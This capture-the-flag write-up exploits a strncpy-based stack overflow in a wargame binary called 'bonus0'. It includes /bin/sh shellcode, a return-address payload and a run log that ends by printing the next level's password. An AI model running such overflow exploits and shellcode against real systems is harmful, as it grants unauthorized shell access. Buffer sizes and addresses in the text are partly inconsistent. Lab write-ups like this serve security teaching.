### Source Code

```c
char* p(char* arg1, char* arg2)
{
    puts(arg2);
    char buf[0x1008];
    read(0, &buf, 0x1000);
    *strchr(&buf, 0xa) = 0;
    return strncpy(arg1, &buf, 0x14);
}

char* pp(char* arg1)
{
    char var_34[0x14];
    p(&var_34, " - ");
    char var_20[0x14];
    p(&var_20, " - ");
    strcpy(arg1, &var_34);
    int32_t i = 0xffffffff;
    char* edi = arg1;
    
    while (i)
    {
        bool cond:0_1 = 0 != *edi;
        edi = &edi[1];
        i -= 1;
        
        if (!cond:0_1)
            break;
    }
    
    *(~i - 1 + arg1) = 0x20;
    return strcat(arg1, &var_20);
}

int32_t main(int32_t argc, char** argv, char** envp)
{
    char str[0x2a];
    pp(&str);
    puts(&str);
    return 0;
}
```


### 1. Vulnerability Analysis

The program structure looks like this:

- **main**: Allocates a 54-byte buffer. It calls `pp` to fill it.
- **pp**: Calls `p` twice to fill two local 20-byte buffers (`var_34` and `var_20`). It then uses `strcpy` and `strcat` to move those into the buffer passed from `main`.
- **p**: Uses `read(0, buf, 4096)` and then `strncpy(dest, buf, 20)`.

#### The `strncpy` flaw

`strncpy` is used to copy 20 bytes. If the input is 20 bytes or longer, `strncpy` does **not** add a null terminator.

#### The `pp` overflow

In `pp`, the code does something like this:

```c
p(var_34, " - ");
p(var_20, " - ");

strcpy(main_buffer, var_34);
main_buffer[strlen(main_buffer)] = ' ';
strcat(main_buffer, var_20);
```

If we provide exactly 20 bytes to the first `p`, `var_34` is not null-terminated. When `strcpy(main_buffer, var_34)` runs, it continues reading into `var_20` until it finds a null byte. This effectively copies both buffers into `main_buffer` before the `strcat` even happens.

### 2. Exploit Strategy

We use an environment variable to host our shellcode because the stack space in `main` is tight.

#### Step 1: Environment setup

We create a large "landing zone" using a NOP sled (`0x90`) so we do not have to be pixel-perfect with the memory address:

```bash
export SHELLCODE=$(python -c 'print "\x90"*1000 + "\x31\xc0\x50\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e\x89\xe3\x89\xc1\x89\xc2\xb0\x0b\xcd\x80"')
```

#### Step 2: Finding the target

In `gdb`, we find the address of `SHELLCODE`:

```gdb
(gdb) p (char *)getenv("SHELLCODE")
$1 = 0xbffff4fe
```

Since the stack shifts slightly outside of `gdb`, we add ~500 bytes to land in the middle of the NOPs: `0xbffff6f2`. The exact adjustment compensates for differences between the stack layout under `gdb` and during a normal run; in practice you may need to tweak this value slightly on your own system by trial and error.

#### Step 3: Crafting the payload

We need to overwrite the return address of `main`. Through testing and disassembly, we know the return address is at an offset of 9 bytes into the second input after the concatenation occurs.

- **Input 1**: 20 `"A"` characters (to break the null terminator).
- **Input 2**: 9 bytes of padding + address (4 bytes) + padding to keep it under 20 bytes.

The 9‑byte offset into the second input was found empirically by sending patterns of different lengths and checking where the return address changed in `gdb`. You can reproduce this by experimenting with incremental padding lengths or using cyclic patterns to locate the exact overwrite position.

```bash
(python -c 'print "A"*20'; python -c 'print "A"*9 + "\xf2\xf6\xff\xbf" + "A"*7'; cat) | ./bonus0
```

### 3. Why it works

- `strncpy` fills `var_34` with 20 `"A"`s and no null byte.
- `strcpy` in `pp` sees 20 `"A"`s plus the contents of `var_20`.
- The final `strcat` pushes the total length beyond the 54 bytes allocated in `main`.
- The return address of `main` is overwritten with `0xbffff6f2`.
- When `main` returns, it jumps to the NOP sled in the environment variable, slides down, and executes `/bin/sh`.


### Example Exploit Run

```bash
(python -c 'print "A"*20'; python -c 'print "A"*9 + "\x50\xf8\xff\xbf" + "A"*7'; cat) | ./bonus0
 - 
 - 
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAP???AAAAAAA??? AAAAAAAAAP???AAAAAAA???
ls
ls: cannot open directory .: Permission denied
whoami
bonus1
cat /home/user/bonus1/.pass
cd1f77a585965341c37a1774a1d1686326e1fc53aaa5459c840409d4d06523c9
```